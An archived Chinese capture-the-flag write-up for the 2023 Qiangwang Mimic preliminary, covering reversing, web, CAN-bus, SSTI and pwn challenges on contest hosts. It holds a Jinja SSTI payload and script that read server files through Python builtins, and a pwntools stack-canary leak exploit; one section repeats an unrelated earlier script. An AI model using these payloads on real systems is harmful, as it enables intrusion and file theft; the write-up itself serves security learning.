---
title: 2023强网拟态初赛WriteUp
author: IX221
blog_name: 摘星阁
blog_url: https://ix221.github.io/
source_url: https://ix221.github.io/2023/11/13/2023%E5%BC%BA%E7%BD%91%E6%8B%9F%E6%80%81%E5%88%9D%E8%B5%9BWriteUp
published_at: '2023-11-13'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- WriteUp
summary: 尽力了，呼呼呼 - sha1 - 反调试 下载附件运行无果 OK，没思路就动调，找输入的地方下断点 有几个反调试 遇到jz/jnz的指令，改标志位直接过 （通常过反调试的方法，那就是运行，退出程序的前几条指令修改即可） 然后会到输入的地方
  N17EHf1DWHD40DWH/f79E05EfIH1E179E1 2e95a...
license: 版权归原作者所有
content_hash: sha256:6743c9de1836b7ee2a8b261512e52a16590257691847011bf35d5f0655bd62d3
---

> **原文标题**：2023强网拟态初赛WriteUp
> **作者 / 博客**：IX221（[摘星阁](https://ix221.github.io/)）
> **原文链接**：<https://ix221.github.io/2023/11/13/2023%E5%BC%BA%E7%BD%91%E6%8B%9F%E6%80%81%E5%88%9D%E8%B5%9BWriteUp>
> **发布日期**：2023-11-13 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 前言

尽力了，呼呼呼

![image-20231113101756324](./images/01.webp)

# fisher - sha1/反调试

- sha1
- 反调试

下载附件运行无果

OK，没思路就动调，找输入的地方下断点

有几个反调试

![img](./images/02.webp)

遇到jz/jnz的指令，改标志位直接过

（通常过反调试的方法，那就是运行，退出程序的前几条指令修改即可）

![img](./images/03.webp)

然后会到输入的地方

![img](./images/04.webp)

![img](./images/05.webp)

![img](./images/06.webp)

![img](./images/07.webp)

N17EHf1DWHD40DWH/f79E05EfIH1E179E1

2e95a5c5f9643df668d3965a6cdf19541bc0496b

发现了主要将函数call

好熟悉的函数，

![img](./images/08.webp)

查MSCN

[ALG_ID (Wincrypt.h) - Win32 apps | Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/seccrypto/alg-id)

![img](./images/09.webp)

结合上面的字符串

2e95a5c5f9643df668d3965a6cdf19541bc0496b

解密，得到

![img](./images/10.webp)

6c324d2c86a72b864a22f30e46d20220

提交，正确

flag{6c324d2c86a72b864a22f30e46d20220}

# find me and crack me - md5/DES

- md5
- DES/ECB key=PKcs7

右键看源代码

![img](./images/11.webp)

key先base64后md5

enc base64

![img](./images/12.webp)

DES ECB解密 key是PKcs7

![img](./images/13.webp)

这儿因为时间戳生成密钥有时间限制，

要么手速快一点，要么写个脚本无缝请求到

像我这样手残+nao残选择

丢给GPT写个自动脚本

```python
import re
from requests import get

url = "http://web-909b263e7b.challenge.xctf.org.cn/"
url1 = "http://web-909b263e7b.challenge.xctf.org.cn//mimic_storage"
url2 = "http://web-909b263e7b.challenge.xctf.org.cn//getflag?sec={}&path=MVhuOtClaoE5899iOuiSWkvqxsrRimmb"
a = get(url1)
res = re.findall("[0-9]*", a.text)
num = (res[-3])
b = get(url2.format(num))
print(b.text)
```

flag{bWltaWMtQ3RmLVd1SmlhbmdYaW5n}

# 用户鉴权 - json

- 听人劝吃饱饭
- JSON

第一步 /nudm-ueau

第二步

/nudm-ueau/v1/suci-0-460-00-0-0-0-0123456001/security-information/generate-auth-data

提示 please try other methods

![img](./images/14.webp)

使用Burp抓包，改POST请求

![img](./images/15.webp)

得到这个，根据提示，指定JSON发包

servingNetworkName is nil,ausfInstanceId is nil

```python
import re
from requests import get

url = "http://web-909b263e7b.challenge.xctf.org.cn/"
url1 = "http://web-909b263e7b.challenge.xctf.org.cn//mimic_storage"
url2 = "http://web-909b263e7b.challenge.xctf.org.cn//getflag?sec={}&path=MVhuOtClaoE5899iOuiSWkvqxsrRimmb"
a = get(url1)
res = re.findall("[0-9]*", a.text)
num = (res[-3])
b = get(url2.format(num))
print(b.text)
```

得到

200

{“tips”:”now is step2,please to step3:use url /nudm-ueau/v1/suci-0-460-00-0-0-0-0123456001/ctf-data?flag=XXXX”,”description”:”now you get the rand,rand is 666c61677b3332677364673637396b61647d”,”hints”:”flag is in the rand,base64/4”}

然后转hex，得到flag

flag{32gsdg679kad}

# Tbox Can

- Can协议分析，十六进制转字符串

用excel打开can_data.csv

复制data一整列到cyberchef

![image-20231113102723398](./images/16.webp)

将PPASS复制下来，删掉Q，R，S，T后的到L0GIC_ANA1YSIS_CAN_FOR_FUN得到flag

flag{L0QGIC_ANAR1YSIS_CSAN_FOR_TFUN}

# 用户登记系统 - ssti/fenjing

- SSTI

绕过关键词和字符过滤，逐个数组读出

```python
import requests
url = 'http://116.63.134.105/index.php'
flag = ''
for i in range(500,600):
    postdata = 'name={{"".__class__.__base__.__subclasses__()[103].__init__.__globals__.__builtins__["open"]("/tmp/fla""g").read()[%d]}}' % i
    data = {
    "name":postdata
    }

    r= requests.post(url,data)
    flag+=r.text[13]
    print(flag)
print(flag)
```

![image-20231113102835160](./images/17.webp)

输入框输入

```bash
{{().class.base.subclasses()[148].init.globals["buil""tins"].open("/tmp/fla""g").read().title()}}
```

得到flag

flag{u_win_have_fun}

# 拟态控制器 - 泄露canary

- 保护全开的返回地址爆破
- 泄露canary

先用第一个read泄露%s的canary，再用第二个read填入cnaary后爆破ret返回地址因为只差一字节

脚本如下：

```python
from pwn import *
from ctypes import *
#from LibcSearcher import *
context(os='linux', arch='amd64', log_level='debug')
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
def get_shell() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def inter() : p.interactive()
#p = process('./controller_pwn')
p=remote("pwn-456459a486.challenge.xctf.org.cn", 9999, ssl=True)
elf = ELF('./controller_pwn')
payload=b'a'*0x29
#debug()
pop=0x943
sa(b'command:',payload)
rl(b'a'*0x29)
canary= u64(p.recv(7).rjust(8))
print('ok=>'+hex(canary))
can = (canary & 0xffffffffffffff00) | 0x00  # 将最后四位清零
print('ok=>'+hex(can))
rbp=u64(p.recv(8))
print('ok=>'+hex(rbp))
payload=b'b'*0x28+p64(can)+b'c'*0x8+b'\n'
#rl(b'c')
#canary = u64(p.recv(7).rjust(8))
#print('canary->'+hex(canary))
#payload=b'b'*0x28+p64(canary)+
s(payload)
inter()
```

![image-20231113102544263](./images/18.webp)
